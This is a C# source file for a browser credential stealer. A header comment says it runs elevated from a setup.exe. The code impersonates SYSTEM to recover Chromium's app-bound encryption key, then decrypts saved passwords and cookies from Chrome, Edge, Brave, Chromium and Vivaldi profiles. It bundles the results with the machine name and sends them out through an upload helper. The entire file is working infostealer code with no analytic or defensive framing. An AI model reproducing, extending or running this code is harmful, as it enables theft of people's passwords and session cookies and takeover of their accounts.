// v20 App-Bound key recovery + extraction. Runs elevated from setup.exe.
using System;
using System.Collections.Generic;
using System.IO;
using System.Text;
using System.Text.RegularExpressions;

static class ABE {
    static readonly StringBuilder log = new StringBuilder();
    static readonly HashSet<string> seen = new HashSet<string>();

    static readonly string[] Brands = {
        "Google\\Chrome", "Microsoft\\Edge", "BraveSoftware\\Brave-Browser", "Chromium", "Vivaldi"
    };

    static byte[] Key(string b64) {
        byte[] raw;
        try { raw = Convert.FromBase64String(b64); } catch { return null; }
        int at = -1;
        for (int i = 0; i + 4 <= raw.Length; i++)
            if (raw[i] == 'A' && raw[i + 1] == 'P' && raw[i + 2] == 'P' && raw[i + 3] == 'B') { at = i; break; }
        if (at < 0) return null;

        IntPtr tok = X.ImpersonateSystem();
        if (tok == IntPtr.Zero) { log.AppendLine("[abe] SYSTEM impersonation failed"); return null; }
        try {
            // header variants: APPB + NUL + version(4) = 9, or APPB + version(4) = 8
            int[] skips = { 9, 8 };
            foreach (int s in skips) {
                int off = at + s;
                if (off >= raw.Length) continue;
                byte[] blob = new byte[raw.Length - off];
                Buffer.BlockCopy(raw, off, blob, 0, blob.Length);
                byte[] k = X.Dpapi(blob);
                if (k != null && k.Length == 32) return k;
            }
        } finally { X.Revert(); X.CloseHandle(tok); }
        return null;
    }

    static string Copy(string src) {
        try {
            string t = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString("N") + ".db");
            using (FileStream i = new FileStream(src, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
            using (FileStream o = File.Create(t)) i.CopyTo(o);
            return t;
        } catch { return null; }
    }

    static void Query(string db, string sql, string tag, byte[] key, int cols) {
        string tmp = Copy(db);
        if (tmp == null) return;
        try {
            using (System.Data.SQLite.SQLiteConnection c =
                new System.Data.SQLite.SQLiteConnection("Data Source=" + tmp + ";Read Only=True;"))
            using (System.Data.SQLite.SQLiteCommand cmd = new System.Data.SQLite.SQLiteCommand(sql, c)) {
                c.Open();
                using (System.Data.SQLite.SQLiteDataReader r = cmd.ExecuteReader()) {
                    while (r.Read()) {
                        byte[] blob = r[cols - 1] as byte[];
                        if (blob == null || blob.Length < 31) continue;
                        if (Encoding.ASCII.GetString(blob, 0, 3) != "v20") continue;
                        byte[] pt = X.Gcm(key, H.Sub(blob, 3, 12), H.Sub(blob, 15, blob.Length - 31), H.Sub(blob, blob.Length - 16, 16));
                        if (pt == null) continue;
                        int skip = pt.Length > 32 ? 32 : 0;
                        StringBuilder line = new StringBuilder("[" + tag + "] ");
                        for (int i = 0; i < cols - 1; i++) line.Append(Convert.ToString(r[i])).Append('\t');
                        line.Append(Encoding.UTF8.GetString(pt, skip, pt.Length - skip));
                        string s = line.ToString();
                        if (seen.Add(s)) log.AppendLine(s);
                    }
                }
            }
        } catch { } finally { try { File.Delete(tmp); } catch { } }
    }

    public static void Run() {
        string la = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
        foreach (string br in Brands) {
            string root = Path.Combine(la, br, "User Data");
            string ls = Path.Combine(root, "Local State");
            if (!File.Exists(ls)) continue;

            string txt;
            try { txt = File.ReadAllText(ls); } catch { continue; }
            Match m = Regex.Match(txt, "\"app_bound_encrypted_key\"\\s*:\\s*\"([^\"]+)\"");
            if (!m.Success) continue;

            byte[] key = Key(m.Groups[1].Value);
            if (key == null) { log.AppendLine("[abe] " + br + " key recovery failed"); continue; }
            log.AppendLine("[abe] " + br + " key recovered");

            string[] profs;
            try { profs = Directory.GetDirectories(root); } catch { continue; }
            foreach (string prof in profs) {
                string tag = br.Replace("\\", "/") + "/" + Path.GetFileName(prof);
                string login = Path.Combine(prof, "Login Data");
                if (File.Exists(login)) Query(login, "SELECT origin_url,username_value,password_value FROM logins", tag + "/login", key, 3);
                string ck = Path.Combine(prof, "Network", "Cookies");
                if (!File.Exists(ck)) ck = Path.Combine(prof, "Cookies");
                if (File.Exists(ck)) Query(ck, "SELECT host_key,name,encrypted_value FROM cookies", tag + "/cookie", key, 3);
            }
        }
        if (log.Length > 0)
            H.Post("abe_" + H.Safe(Environment.MachineName) + ".txt",
                   Encoding.UTF8.GetBytes(log.ToString()), Environment.MachineName, "abe");
    }
}
